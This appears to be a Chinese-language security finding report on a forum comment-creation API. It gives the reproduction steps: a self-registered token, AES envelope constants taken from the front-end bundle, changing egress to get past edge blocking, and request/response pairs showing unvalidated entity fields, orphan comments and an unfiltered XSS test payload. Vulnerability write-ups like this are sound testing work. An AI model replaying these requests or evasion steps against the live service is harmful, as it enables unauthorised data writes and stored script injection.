# bbs 评论创建接口业务写入校验缺失（entityType / entityId / content）

## 前置条件
1) 一个自注册会员 token（注册仅需图片验证码，无需手机/邮箱），放 `X-API-TOKEN`。
2) 从公开前端 bundle 取 `/xxxx/` 私密信道常量：AES-256-CBC key/iv、`X-API-SITE`、`X-API-XXX`、
   `X-API-CLIENT`，以及 `X-API-HACK-XXXXX` 的签名算法。这些是前端硬编码公开常量，不是凭据。
3) 请求形态：
   - URL = `/xxxx/` + `b64(AES-256-CBC(ts_sec + "/bbs/api/v1/comment/create"))`
   - body = `b64(AES-256-CBC(json))`
   - 头：`X-API-SITE` / `X-API-TOKEN` / `X-API-XXX` / `X-API-HACK-XXXXX` / `X-API-CLIENT: web`
     / `Content-Type: application/json`
4) 出口需能访问目标（直连常 ALB 403 / TLS EOF，换出口并带 Chrome UA）。

## 0. 契约定位（先做，避免把字段名错当成漏洞）
| body（解密后） | 响应 |
|---|---|
| `{}` | 200 `{"status_code":6006,"message":"参数非法"}` |
| `{"topicId":1,"content":"..."}` | 6006（字段名不匹配） |
| `{"entityType":"topic","entityId":1,"content":"..."}` | 6006「动态不存在」（三字段已绑定并触发实体查找） |

## 1. 任意 entityType 通过（无枚举白名单）
```json
{"entityType":"zzz","entityId":1,"content":"ARTEX_C_<ts>_zzz"}
```
响应：
```json
{"status_code":6000,"message":"评论成功","data":{"comment":{"id":154947,"user":{"id":446509,"username":"<自建会员>","siteId":9037,"memberId":2564136},"entityType":"zzz","entityId":1,"content":"ARTEX_C_<ts>_zzz","status":0,"createTime":1794424191000},"reviewStatus":false}}
```
换 `"post"/"moment"/"dynamic"/"article"/"comment"` 均 6000，`comment.id` 连续递增（实测 154947→154957）。

## 2. entityId 不做存在性校验 → 孤儿评论
```json
{"entityType":"post","entityId":999999,"content":"ARTEX_<ts>"}
```
→ 6000，`comment.entityId=999999`（无外键完整性校验）。

## 3. 内容未过滤（HTML/脚本可入库）
```json
{"entityType":"post","entityId":1,"content":"<img src=x onerror=alert(1)>ARTEX_<ts>"}
```
→ 6000，`comment.content` 原样回显；`reviewStatus=false`，创建即生效无审核门。

## 4. 批量赋值阴性（作者/租户由 token 派生）
在同 body 追加 `userId=30002`、`memberId=1490077`、`siteId=4000`、`authorId=1490077`、
`status=1`、`createTime=1`、`quoteUserId=30002`：
- 回显仍为 `comment.user.id=<token用户>`、`siteId=<token站点>`、`memberId=<token会员>`
- `status=0`、`createTime` 为服务端毫秒
→ 不能借此冒充他人或跨租户写入。

## 5. 回读通道
- `POST /bbs/api/v1/topic {"topicId":1}` → `comments.totalCount=0`（评论容器恒空）
- `/bbs/api/v1/comment`、`/bbs/api/v1/comment/list` → HTTP 404 `404 page not found`
- 因此落库证据取 create 响应中的连续自增 `id` 与服务端 `createTime`。

## 判据与边界
- 6000 + 连续 `comment.id` + 服务端 `createTime` = 真实落库。
- 6001 = token 缺失/失效；6006 = 字段契约不匹配（`entityType=topic` 时服务端会做实体查找）。
- 403 / TLS EOF = 边缘拦截，换出口或使用 `/xxxx/` 信封。
- 影响：任意登录会员可无限写入指向任意/不存在实体的评论行（脏数据/容量消耗）；
  内容未过滤是存储型 XSS 的前提，但该产品前端无 bbs 评论渲染面，未证实同源执行；
  未取得后台/服务器/数据库权限。
